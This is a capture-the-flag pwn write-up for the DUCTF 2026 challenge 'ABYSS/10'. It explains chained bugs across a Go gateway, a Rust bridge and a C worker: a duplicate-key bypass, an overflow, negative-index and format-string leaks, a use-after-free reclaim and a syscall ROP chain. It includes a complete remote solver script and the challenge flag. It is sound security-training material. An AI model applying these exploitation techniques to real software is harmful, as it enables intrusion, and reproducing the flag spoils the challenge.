===============================================================================
DUCTF 2026 - ABYSS/10 — The Ten-Fold Fault Writeup
Category: Pwn
Points: 500
Author: abdullah790
===============================================================================

CHALLENGE DESCRIPTION:
----------------------
ABYSS/10 chains vulnerabilities across a Go JSON gateway, a Rust bridge, and a
native C worker. The worker exposes ten ordered gates and permits the flag to
be read only through a syscall ROP chain; the service provides no shell.

FILES PROVIDED:
---------------
- Challenge source archive: `files/pwn_abyss_10-—-the-ten-fold-fault.zip`
- `solve.py`: complete remote solver and stage-8 session sampler

SOLUTION:
---------

1. BYPASS THE GO GATEWAY AND UNLOCK RUST STAGES 3–4

   The gateway's regex checks the first `route` key, while Go's JSON decoder
   keeps the last one. Send duplicate keys (`public`, then `vault`). The
   channel `70455` (`0x11337`) passes the minimum check and truncates to the
   privileged `0x1337` as a `uint16`.

   In Rust, `PUSH 184` passes because the length is cast to signed `i8`, but
   copies 184 bytes into a structure whose `role` field begins after 48 bytes.
   Put `PHASE3_MAGIC` at offset 48. Then write the stage-4 gate with `POKE`
   indices -8 through -1, which underwrite `Permit.gate`:

   `rol(PHASE3_MAGIC, 19) ^ 0x8BCD0F171E2D3C4B`.

2. LEAK THE NATIVE PROOFS AND ADVANCE STAGES 5–7

   `READ5` accepts negative indices. Reading `public_bytes[-8..-1]` leaks the
   adjacent random `probe.secret`, which unlocks stage 5. At stage 6, the
   `FMT6` format-string bug leaks `format_key`, the callback address, PIE
   gadgets, and the path/buffer pointers. The format uses positions 1–12
   contiguously because fortified glibc formatting rejects skipped indices.

   The stage-7 copy checks against the whole 40-byte aggregate instead of the
   24-byte buffer. Send 24 filler bytes followed by:

   `rol(secret, 13) ^ format_key ^ 0x9E3AC47BF1862D50`.

3. RECLAIM THE DANGLING NOTE AND ESCALATE THE CALLBACK

   Stage 8 frees a 40-byte `note`, then checks its dangling pointer after a
   same-size allocation. The Rust bridge creates a `CString` for each `CORE`
   request. A 39-byte request plus its terminating NUL requests exactly 40
   bytes and reclaims the freed note from tcache. Its last byte is necessarily
   NUL, so the derived stage-8 proof must have a zero high byte. The command
   also crosses Go/Rust as UTF-8, so its first seven proof bytes must be a
   valid UTF-8 suffix. `solve.py` checks both conditions before using the
   current proof; if they do not hold, it reconnects for fresh per-session
   randomness.

   Repeated FMT6 allocator grooming did not fill the target's tcache bin, so
   the final exploit uses the exact-size CString path instead.

   `RECLAIM8` installs the full proof in its replacement object, allowing both
   the stale alias and the live owner to pass `USE8`. At stage 9, overwrite the
   callback at offset 40 with the leaked `callback_escalate` pointer and call
   it to advance to stage 10.

4. READ THE FLAG WITH ROP AND RETURN A GATEWAY DELIMITER

   The final stack overwrite places RIP at offset `0x98`. The leaked gadgets
   perform `open(path, 0)`, `read(fd, buffer, 0x100)`, and `write(1, buffer,
   0x100)`. The worker's seccomp policy denies `execve` and `execveat`, so no
   shell is needed.

   The gateway reads worker output through a newline-delimited reader and
   discards an unterminated final line when the worker exits. After writing
   the flag buffer, the ROP chain uses allowed syscall 318 (`getrandom`) to
   fill the no-longer-needed heap context with 4 KiB, then writes that data.
   The random tail supplies a newline delimiter with overwhelming
   probability. The solver trims the zero padding and random tail after the
   flag's closing brace.

   Run the complete solver from this challenge folder:

   ```bash
   python solve.py
   ```

   A compatible stage-8 proof is sampled automatically across fresh sessions.
   Each individual attempt keeps its proof chain on one connection.

   Successful remote output:

   ```text
   <- OK 8/10
   <- OK 9/10
   <- DUCTF{abYss_t3N_Fo1D_faUl7_crossed_every_B0uNdarY_iN_0ne_conN3c71oN}
   ```

SOLVER SCRIPT:
-------------
```python
#!/usr/bin/env python3
"""Solve ABYSS/10, retrying fresh sessions until stage 8's UTF-8 proof fits."""
import json
import re
import socket
import ssl
import struct


HOST = "abyss-5d2a4b87564f.inst.ductf.com"
PORT = 1337
MASK64 = (1 << 64) - 1


class RetrySession(RuntimeError):
    """This worker's random stage-8 proof cannot cross the UTF-8 bridge."""


def p64(x):
    return struct.pack("<Q", x & MASK64)


def u64(x):
    return struct.unpack("<Q", x)[0]


def rol(x, n):
    return ((x << n) | (x >> (64 - n))) & MASK64


def stale_cstring(gate):
    """Use CORE's 40-byte inner CString to overwrite the dangling note."""
    gate_bytes = p64(gate)
    # A 39-byte request plus CString's NUL is malloc(40).  The NUL becomes the
    # final byte of note.auth, hence this exact allocation requires it to be 0.
    if gate_bytes[-1] != 0:
        raise RetrySession(f"stage-8 proof needs zero terminator: {gate_bytes.hex()}")
    base = b"STATE"
    # If gate starts with continuation bytes, finish a valid UTF-8 code point
    # immediately before it. The bytes after the gate are the CString NUL.
    tails = [b""]
    tails += [bytes([lead]) for lead in range(0xC2, 0xE0)]
    tails += [bytes([lead]) for lead in range(0xE0, 0xF0)]
    tails += [bytes([lead]) for lead in range(0xF0, 0xF5)]
    for tail in tails:
        prefix = base + b" " * (32 - len(base) - len(tail)) + tail
        candidate = prefix + gate_bytes[:7]
        try:
            assert len(candidate) == 39
            return "CORE " + candidate.decode("utf-8")
        except UnicodeDecodeError:
            pass
    raise RetrySession(f"stage-8 proof is not UTF-8 representable: {gate_bytes.hex()}")


class Abyss:
    def __init__(self):
        raw = socket.create_connection((HOST, PORT), timeout=10)
        self.sock = ssl.create_default_context().wrap_socket(raw, server_hostname=HOST)
        self.file = self.sock.makefile("rwb", buffering=0)
        print(self.recv())

    def recv(self):
        line = self.file.readline()
        if not line:
            raise EOFError("connection closed")
        reply = line.rstrip(b"\r\n").decode("latin-1")
        # The worker writes a fixed-size buffer; strip its zero padding after
        # the gateway's line reader has received the terminating newline.
        if reply.startswith("DUCTF{") and "}" in reply:
            reply = reply[: reply.index("}") + 1]
        return reply

    def command(self, line):
        reply = self.command_many([line])[0]
        return reply

    def command_many(self, lines):
        # Raw construction deliberately preserves the duplicate route keys.
        for line in lines:
            envelope = (
                b'{"route":"public","channel":70455,"route":"vault","line":'
                + json.dumps(line).encode()
                + b"}\n"
            )
            self.file.write(envelope)
        replies = [self.recv() for _ in lines]
        for reply in replies:
            print(f"<- {reply}")
        return replies


def required(reply, expected):
    if reply != expected:
        raise RuntimeError(f"expected {expected!r}, got {reply!r}")


def solve_once():
    io = Abyss()

    # Rust stages 3 and 4.
    phase3_magic = 0x51A7BACC1E035E62
    push = b"\0" * 48 + p64(phase3_magic) + b"\0" * (184 - 56)
    phase4_gate = rol(phase3_magic, 19) ^ 0x8BCD0F171E2D3C4B
    stage3_4 = [f"PUSH 184 {push.hex()}"]
    stage3_4.extend(f"POKE {index} {byte:02x}" for index, byte in zip(range(-8, 0), p64(phase4_gate)))
    replies = io.command_many(stage3_4)
    required(replies[0], "OK 3/10")
    required(replies[-1], "OK 4/10")

    # C stage 5: the secret sits immediately before public_bytes.
    reads = io.command_many([f"CORE READ5 {i}" for i in range(-8, 0)])
    secret = u64(bytes(int(reply.split()[1], 16) for reply in reads))
    required(io.command(f"CORE AUTH5 {secret}"), "OK 5/10")

    # C stage 6: recover the key plus all relevant PIE addresses at once.
    # glibc's fortified printf rejects a positional sequence that skips %1.
    positions = list(range(1, 13))
    fmt = ".".join(f"%{i}$p" for i in positions)
    parts = io.command(f"CORE FMT6 {fmt.encode().hex()}").split(".")
    leaks = dict(zip(positions, (int(part, 16) for part in parts)))
    format_key = leaks[2]
    required(io.command(f"CORE AUTH6 {format_key}"), "OK 6/10")

    # C stage 7: fill 24 bytes then replace its adjacent gate.
    gate7 = rol(secret, 13) ^ format_key ^ 0x9E3AC47BF1862D50
    required(io.command(f"CORE OVER7 {(b'X' * 24 + p64(gate7)).hex()}"), "OK 7/10")

    # C stage 8: make a 39-byte UTF-8 CString whose terminator supplies auth[7].
    # Its 40-byte allocation reclaims the just-freed note from tcache.
    required(io.command("CORE FREE8"), "OK freed")
    gate8 = rol(format_key, 29) ^ secret ^ 0x5CF20BC0A14E89D7
    required(io.command(stale_cstring(gate8)), "STATE native=8")
    required(io.command(f"CORE RECLAIM8 {(b'Y' * 32 + p64(gate8)).hex()}"), "OK recycled")
    required(io.command("CORE USE8"), "OK 8/10")

    # C stage 9: callback follows the 40-byte contents array.
    required(io.command(f"CORE WRITE9 {(b'Z' * 40 + p64(leaks[3])).hex()}"), "OK buffer_written")
    required(io.command("CORE CALL9"), "OK 9/10")

    # C stage 10: syscall-only open/read/write ROP.
    pop_rax, pop_rdi, pop_rsi, pop_rdx = (leaks[i] for i in range(4, 8))
    syscall, rax_to_rdi = leaks[8], leaks[9]
    path, buffer = leaks[11], leaks[12]
    rop = [
        pop_rax, 2, pop_rdi, path, pop_rsi, 0, syscall,  # open
        rax_to_rdi, pop_rax, 0, pop_rsi, buffer, pop_rdx, 0x100, syscall,  # read
        # read left rsi=buffer and rdx=0x100 intact.
        pop_rax, 1, pop_rdi, 1, syscall,  # write flag bytes
        # The gateway forwards worker output only after seeing '\\n'. Fill
        # the now-dead context with random bytes and write them; a 4 KiB block
        # contains a newline with overwhelming probability.
        pop_rax, 318, pop_rdi, leaks[1], pop_rsi, 0x1000, pop_rdx, 0, syscall,
        pop_rax, 1, pop_rdi, 1, pop_rsi, leaks[1], pop_rdx, 0x1000, syscall,
        pop_rax, 60, pop_rdi, 0, syscall,  # exit
    ]
    payload = b"A" * 0x98 + b"".join(p64(value) for value in rop)
    if len(payload) > 512:
        raise RuntimeError(f"ROP payload exceeds worker cap: {len(payload)}")
    flag = io.command(f"CORE ROP10 {payload.hex()}")
    if not re.fullmatch(r"DUCTF\{[^}]+\}", flag):
        raise RetrySession(f"worker output was not a complete flag: {flag!r}")
    return flag


def main():
    attempt = 0
    while True:
        attempt += 1
        try:
            solve_once()
            return
        except RetrySession as exc:
            print(f"session {attempt}: {exc}; reconnecting")


if __name__ == "__main__":
    main()

```

TOOLS USED:
-----------
- Python 3 standard library: TLS socket, JSON envelope, packing and session solver
- Challenge source and bundled worker binary
- `tracealloc.so` for local allocator-path inspection

FLAG:
-----
DUCTF{abYss_t3N_Fo1D_faUl7_crossed_every_B0uNdarY_iN_0ne_conN3c71oN}
